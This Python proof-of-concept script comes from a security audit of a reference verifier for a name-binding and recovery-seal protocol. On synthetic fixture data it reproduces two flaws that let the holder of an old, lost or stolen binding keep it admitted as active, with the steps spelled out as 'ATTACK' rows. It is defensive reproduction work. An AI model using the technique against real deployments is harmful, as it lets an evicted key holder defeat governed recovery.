#!/usr/bin/env python3
"""
PoC ORIG-08 (HIGH) — the `0x0c` recovery automaton silently loses track of the recovery-seal chain,
so a superseded (lost / stolen) binding stays the admitted active binding and a matured governed
recovery is ignored.

Credit: both defects were first reported by the independent audit already published on
`origin/audit/draft16-spec3-auth` @ `c7d3cad` (its AUTH-01 / AUTH-02). This script is an independent
reproduction written against the reference verifier, added because it corrects an over-broad
"VERIFIED" statement of this audit's origin area.

Normative text
  * SPEC-04 §6 (spec/SPEC-04-origin-and-guardianship.md:202, :215): an owner `0x10` inside the
    window restores `B_k` and the recovery capability continues on the continuation seal; a
    pending recovery with no valid `0x10` promotes at the deadline.
  * SPEC-04 §6.1: withheld recovery preimages MUST fail closed (`ORIGIN_STATUS_INCOMPLETE`), never
    resolve to an older binding.
  * SPEC-00 `SL-ARCH-002`: "Unknown, unavailable, or unsupported evidence MUST NEVER degrade to Admit."

Verifier (tools/seallink_verifier.py, `verify_origin_and_status`)
  (A) l.4614-4617: `_inspect_active_rec_seal()` is skipped while `pending_rec is not None`, and
      `_add_cand` (l.4621-4623) only schedules heights `>= cur_h`. A spend of the NEW continuation
      seal that confirms inside a pending window is dropped once the window is resolved by `0x10`:
      the automaton finishes with `err = None`, the old binding active, and an already-spent
      outpoint reported as the live recovery seal. The loss is permanent: the verifier keeps
      watching the dead outpoint, so every later `0x0c` (which can only spend the real
      continuation UTXO) is invisible as well.
  (B) l.4297-4307: for an unknown-preimage `0x0c` whose tx has != 1 outputs paying the recovery
      script, the continuation seal becomes `None` (no burn, no `ORIGIN_STATUS_INCOMPLETE`). After a
      `0x10` cancel the chain of later recoveries is invisible, so a presenter who simply omits
      `recovery_bindings` gets the pre-recovery binding admitted.

Actors: the holder of the OLD binding's name keys (the party governed recovery exists to evict)
needs one ordinary owner-authored `0x10`; in (B) it additionally withholds bundle members.
Preconditions on the institution's transactions: (A) a second `0x0c` issued while the first is
pending; (B) a recovery tx with two outputs paying the recovery script (e.g. change).

Exit status: 0 iff both variants reproduce with their controls behaving.
"""

from __future__ import annotations

import copy
import sys
from pathlib import Path
from typing import Any

sys.dont_write_bytecode = True
sys.path.insert(0, str(Path(__file__).resolve().parents[2] / "tools"))

import build_refusal_matrix as rm  # noqa: E402
import seallink_ref as sl  # noqa: E402
import seallink_verifier as sv  # noqa: E402

G = rm.GENESIS_MAIN
WARD = "id/child-leo"
H1 = 749200          # first 0x0c
DELAY = 144          # name_recovery.delay_blocks of the stock fixture


def status(fx: dict[str, Any]) -> tuple[str, dict[str, Any] | None]:
    v = sv.Tier1Verifier(
        pinned_network="main", pinned_genesis=G, trusted_origin_issuer_pins=fx["trusted_origin_issuer_pins"],
        enforce_schemas=True, require_jsonschema=True,
    )
    st, err = v.verify_origin_and_status(copy.deepcopy(fx["origin_bundle"]), sv.ChainView(copy.deepcopy(fx["chain"])))
    if err:
        return err, None
    assert st is not None
    return f"{st['capacity']}:{st['binding']['name']}", st


def add_recovery(
    fx: dict[str, Any], prev_binding: dict[str, Any], seal_txid: str, seal_vout: int, h_rec: int, name: str, tag: str, *,
    seq: int, n_script_outputs: int = 1,
) -> tuple[dict[str, Any], str]:
    """disposer+arbiter spend the live recovery seal with 0x0c committing a recovery binding to a fresh registration."""
    k_pol = {"kind": "key", "pk": rm._kp(f"orig08-{tag}-owner")["comp"]}
    reg = {"txid": rm._h32(f"orig08-{tag}-reg"), "vout": 0}
    rec_pol = fx["_rec_pol"]
    b = {
        "binding_mode": "recovery", "genesis": G, "name": name, "network": "main",
        "next_recovery_policy": rec_pol, "next_recovery_vout": 0, "origin_id": fx["_origin_id"],
        "owner_policy": k_pol, "registration": reg, "seq": seq,
        "supersedes_binding_id": sl.object_id(prev_binding), "type": "seallink-name-binding/1",
    }
    rtx = rm._h32(f"orig08-{tag}-rtx")
    fx["chain"]["txs"][seal_txid]["outputs"][str(seal_vout)]["spent_by_txid"] = rtx
    fx["chain"]["txs"][rtx] = {
        "confirmed_height": h_rec,
        "inputs": [sv.make_segwit_input(seal_txid, seal_vout)],
        "opreturn_hex": sl.encode_opreturn(0x0C, sl.object_id(b)).hex(),
        "outputs": {str(i): {"script_pubkey_hex": rm._spk_hex(rec_pol)} for i in range(n_script_outputs)},
    }
    fx["origin_bundle"].setdefault("recovery_bindings", []).append(b)
    fx["chain"]["names"][name] = sv.make_name_history(
        name, reg, k_pol, {"link": {"origin": fx["_origin_id"]}}, first_height=h_rec - 10, update_height=h_rec + 2
    )
    return b, rtx


def old_owner_0x10(fx: dict[str, Any], cancelled: dict[str, Any], height: int, tag: str) -> None:
    """Owner-authored (SIGHASH_ALL) 0x10 by the holder of the OLD binding's name keys, inside the window."""
    upds = fx["chain"]["names"][WARD]["updates"]
    prev = upds[-1]
    pol = prev["owner_policy"]
    spk = sl.compile_script_policy(pol)[0]
    upds.append({
        "block_time": fx["_maj_unix"] - 6000,  # well before calendar majority: childhood, no State-3 lockout
        "confirmed_height": height, "op": "NAME_UPDATE",
        "opreturn_hex": sl.encode_opreturn(0x10, sl.object_id(cancelled)).hex(),
        "output_script_hex": sl.encode_name_output(
            "NAME_UPDATE", spk, name=WARD.encode(), value=sl.jcs_encode({"link": {"origin": fx["_origin_id"]}})
        ).hex(),
        "owner_policy": pol,
        "prev_input": {"sighash_bytes": [1], "txid": prev["txid"], "vout": prev["vout"], "witness_policy": pol},
        "txid": rm._h32(f"orig08-{tag}-0x10"), "vout": 0,
    })


def base() -> tuple[dict[str, Any], dict[str, Any], dict[str, Any]]:
    fx = rm._base_origin_fixture()  # childhood: capacity stays "ward", no State-3 lockout
    b1 = fx["origin_bundle"]["name_binding"]
    rs = fx["origin_bundle"]["origin"]["payload"]["name_recovery"]["recovery_seal"]
    return fx, b1, rs


def block_times(fx: dict[str, Any], *heights: int) -> None:
    fx["chain"]["block_times"] = {str(h + DELAY): fx["_maj_unix"] - 5000 + i for i, h in enumerate(heights)}


def variant_a(with_cancel: bool, second_inside_window: bool, third_later: bool = False) -> dict[str, Any]:
    """rtx1 (B_1 -> leo-2) pending from H1; rtx2 (B_1 -> leo-3) spends rtx1's continuation seal.

    `third_later`: the institution tries again much later with rtx3 (B_1 -> leo-4), spending the real
    on-chain continuation UTXO of rtx2 — the only recovery seal that still exists.
    """
    fx, b1, rs = base()
    c1, rtx1 = add_recovery(fx, b1, rs["txid"], rs["vout"], H1, "id/leo-2", "a1", seq=2)
    h2 = H1 + 10 if second_inside_window else H1 + 300
    _, rtx2 = add_recovery(fx, b1, rtx1, 0, h2, "id/leo-3", "a2", seq=2)
    heights = [H1, h2]
    if third_later:
        add_recovery(fx, b1, rtx2, 0, H1 + 500, "id/leo-4", "a3", seq=2)
        heights.append(H1 + 500)
    if with_cancel:
        old_owner_0x10(fx, c1, H1 + 20, "a")
    block_times(fx, *heights)
    return fx


def variant_b(n_outputs: int, prune: bool) -> dict[str, Any]:
    """rtx1 cancelled by 0x10; rtx2 (B_1 -> leo-3) spends rtx1:0 and matures. Presenter may withhold preimages."""
    fx, b1, rs = base()
    c1, rtx1 = add_recovery(fx, b1, rs["txid"], rs["vout"], H1, "id/leo-2", "b1", seq=2, n_script_outputs=n_outputs)
    old_owner_0x10(fx, c1, H1 + 20, "b")
    add_recovery(fx, b1, rtx1, 0, H1 + 300, "id/leo-3", "b2", seq=2)
    block_times(fx, H1, H1 + 300)
    if prune:
        fx["origin_bundle"]["recovery_bindings"] = []
    return fx


def seal_state(fx: dict[str, Any], st: dict[str, Any] | None) -> str:
    seal = (st or {}).get("active_recovery_seal")
    if not isinstance(seal, dict):
        return f"active_recovery_seal={seal}"
    out = fx["chain"]["txs"][seal["txid"]]["outputs"][str(seal["vout"])]
    return f"active_recovery_seal={seal['txid'][:8]}…:{seal['vout']} spent_on_chain={bool(out.get('spent_by_txid'))}"


def main() -> int:
    ok = True

    def row(label: str, fx: dict[str, Any], want: str | None, *, vuln_if: str | None = None) -> str:
        nonlocal ok
        got, st = status(fx)
        if want is not None:
            good = got == want
            ok &= good
            print(f"  [{'ok ' if good else 'BAD'}] {label:<76} -> {got}")
        else:
            hit = got == vuln_if
            ok &= hit
            print(f"  [{'VULN' if hit else 'safe'}] {label:<75} -> {got}   {seal_state(fx, st)}")
        return got

    print(f"tip={base()[0]['chain']['tip_height']}  first 0x0c @ {H1}, delay {DELAY}")
    print("(A) second 0x0c spends the continuation seal while the first is still pending")
    row("control: 2nd 0x0c AFTER the 1st was cancelled (sequential)", variant_a(True, False), "ward:id/leo-3")
    got_nc, _ = status(variant_a(False, True))
    print(f"  [info] 2nd 0x0c inside the window, nobody cancels (not a control)              -> {got_nc}")
    row("ATTACK : 2nd 0x0c inside the window, old-key holder then sends 0x10", variant_a(True, True), None, vuln_if=f"ward:{WARD}")
    row("ATTACK : ... and a 3rd 0x0c 480 blocks later is ignored too (permanent)", variant_a(True, True, True), None, vuln_if=f"ward:{WARD}")

    print("(B) unknown-preimage 0x0c whose tx has two outputs paying the recovery script")
    row("control: full bundle, 1 continuation output", variant_b(1, False), "ward:id/leo-3")
    row("control: full bundle, 2 matching outputs", variant_b(2, False), "ward:id/leo-3")
    row("control: preimages withheld, 1 continuation output (fails closed)", variant_b(1, True), "ORIGIN_STATUS_INCOMPLETE")
    row("ATTACK : preimages withheld, 2 matching outputs", variant_b(2, True), None, vuln_if=f"ward:{WARD}")

    print()
    print("VULNERABLE: superseded binding admitted as active; matured recovery ignored" if ok else "NOT REPRODUCED (a control or an attack row deviated)")
    return 0 if ok else 1


if __name__ == "__main__":
    sys.exit(main())
